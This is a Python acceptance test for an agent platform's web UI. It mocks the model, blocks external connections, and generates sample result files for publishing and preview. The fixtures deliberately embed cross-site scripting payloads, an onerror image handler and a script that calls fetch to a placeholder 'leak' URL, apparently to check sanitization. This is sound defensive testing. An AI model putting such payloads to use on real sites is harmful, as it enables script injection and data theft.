"""Real native Skill/artifact acceptance on the production React/FastAPI UI.

Usage: .venv/bin/python tests/browser_platform_acceptance.py [--output NEW_DIRECTORY]
The provider is offline; native tools, SQLite, ECharts and Leaflet are real.
"""
from __future__ import annotations

import argparse
import json
import os
from pathlib import Path
import shlex
import socket
import sys

from browser_agri_acceptance import ROOT, start_fixture_server


_FIXTURE_SCRIPT = r'''
from pathlib import Path
import csv, json, struct, zlib
x = [1, 2, 3, 4, 5, 6]
a = [500 + value * 20 for value in x]
b = [490 + value * 25 for value in x]
with Path('summary.csv').open('w', encoding='utf-8', newline='') as stream:
    writer = csv.writer(stream)
    writer.writerow(['阶段', '方案 A', '方案 B'])
    writer.writerows(zip(x, a, b))
chart = {'type': 'chart', 'chart_type': 'line', 'title': '方案比较 · 离线验收样例，非真实预测',
         'x_label': '阶段', 'y_label': '示例指标', 'x': x,
         'series': [{'name': '方案 A', 'values': a}, {'name': '方案 B', 'values': b}]}
Path('comparison.chart.json').write_text(json.dumps(chart, ensure_ascii=False), encoding='utf-8')
geo = {'type': 'FeatureCollection', 'features': [
    {'type': 'Feature', 'id': 1, 'properties': {'name': '验收样区', 'purpose': '离线人工样例'},
     'geometry': {'type': 'Polygon', 'coordinates': [[[120, 30], [120.02, 30], [120.02, 30.02], [120, 30.02], [120, 30]]]}},
    {'type': 'Feature', 'id': 2, 'properties': {'name': '样点', 'untrusted': '<img src=x onerror="window.__mapXss=1">'},
     'geometry': {'type': 'Point', 'coordinates': [120.01, 30.01]}}
]}
Path('area.geojson').write_text(json.dumps(geo, ensure_ascii=False), encoding='utf-8')
Path('report.html').write_text('<h1>离线样例报告</h1><table><tr><th>状态</th><td>完成</td></tr></table>'
    '<script>window.__reportXss=1;fetch("https://example.invalid/leak")</script>'
    '<img src="https://example.invalid/tracker">', encoding='utf-8')
def chunk(name, data):
    return struct.pack('!I', len(data)) + name + data + struct.pack('!I', zlib.crc32(name + data) & 0xffffffff)
pixels = b''.join(b'\0' + bytes([42, 120, 214]) * 32 for _ in range(32))
png = b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('!2I5B', 32, 32, 8, 2, 0, 0, 0)) + chunk(b'IDAT', zlib.compress(pixels)) + chunk(b'IEND', b'')
Path('figure.png').write_bytes(png)
print('created 5 actual output files')
'''


def serve(port: int, home: Path, *, dist_dir: Path | None = None):
    if os.environ.get("AGRI_ACCEPTANCE_CHILD") != "1":
        raise RuntimeError("internal child requires isolated environment")
    skill = home / ".jjkingcode/skills/research-results"
    skill.mkdir(parents=True, exist_ok=True)
    (skill / "SKILL.md").write_text(
        "---\nname: research-results\ndescription: Generate research result files and publish them for preview.\n"
        "allowed-tools: [Bash, PublishArtifact, Read]\ncontext: fork\n---\n"
        "Create and publish the user-requested output files in the current run workspace.\n", encoding="utf-8")
    (skill / "report.py").write_text(_FIXTURE_SCRIPT, encoding="utf-8")
    connect = socket.socket.connect

    def local_connect(sock, address):
        if isinstance(address, tuple) and address[0] not in {"127.0.0.1", "localhost", "::1"}:
            raise RuntimeError("offline acceptance blocked external connection")
        return connect(sock, address)

    socket.socket.connect = local_connect
    from jjkingcode.core import agent
    from jjkingcode.common import config as config_module
    from jjkingcode.core.providers import AssistantTurn, TextChunk
    original_config = config_module.load_config

    def configuration(*args, **kwargs):
        result = original_config(*args, **kwargs)
        result.update(model="openai/gpt-4o-mini", tool_profile="full", permission_mode="accept-all",
                      context_window=65536, max_tokens=4096, log_level="off")
        return result

    config_module.load_config = configuration
    files = ["summary.csv", "comparison.chart.json", "area.geojson", "report.html", "figure.png"]

    def call(name, data, identifier):
        return {"id": identifier, "name": name, "input": data}

    def turn(text="", calls=None):
        return AssistantTurn(text=text, tool_calls=calls or [], in_tokens=1, out_tokens=1)

    def stream(model, system, messages, tool_schemas, config):
        if config.get("_skill_run"):
            names = {item["name"] for item in tool_schemas}
            assert "PublishArtifact" in names and "Bash" in names
            responses = {message.get("tool_call_id"): message["content"] for message in messages if message["role"] == "tool"}
            if "generate" not in responses:
                command = f"{shlex.quote(sys.executable)} {shlex.quote(str(skill / 'report.py'))}"
                yield turn(calls=[call("Bash", {"command": command}, "generate")])
            elif not all(f"publish-{index}" in responses for index in range(len(files))):
                yield turn(calls=[call("PublishArtifact", {"file_path": name}, f"publish-{index}")
                                  for index, name in enumerate(files) if f"publish-{index}" not in responses])
            else:
                published = [json.loads(responses[f"publish-{index}"]) for index in range(len(files))]
                if not all(item.get("status") == "published" for item in published):
                    raise RuntimeError("fixture publication failed: " + json.dumps(published, ensure_ascii=False))
                text = "已生成并发布5个离线验收结果。数据是人工样例，不是真实模型预测。"
                yield TextChunk(text)
                yield turn(text)
            return
        text = "当前没有指定技能。请从技能中心选择实际安装的能力。"
        yield TextChunk(text)
        yield turn(text)

    agent.stream = stream
    start_fixture_server(port, dist_dir)


def run(output: Path | None = None):
    from browser_modern_acceptance import run as modern_run
    return modern_run("platform", output)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--output", type=Path)
    parser.add_argument("--serve", type=int, help=argparse.SUPPRESS)
    parser.add_argument("--home", type=Path, help=argparse.SUPPRESS)
    args = parser.parse_args()
    if args.serve is not None:
        if args.home is None:
            parser.error("internal child requires --home")
        serve(args.serve, args.home)
    else:
        run(args.output)


if __name__ == "__main__":
    main()
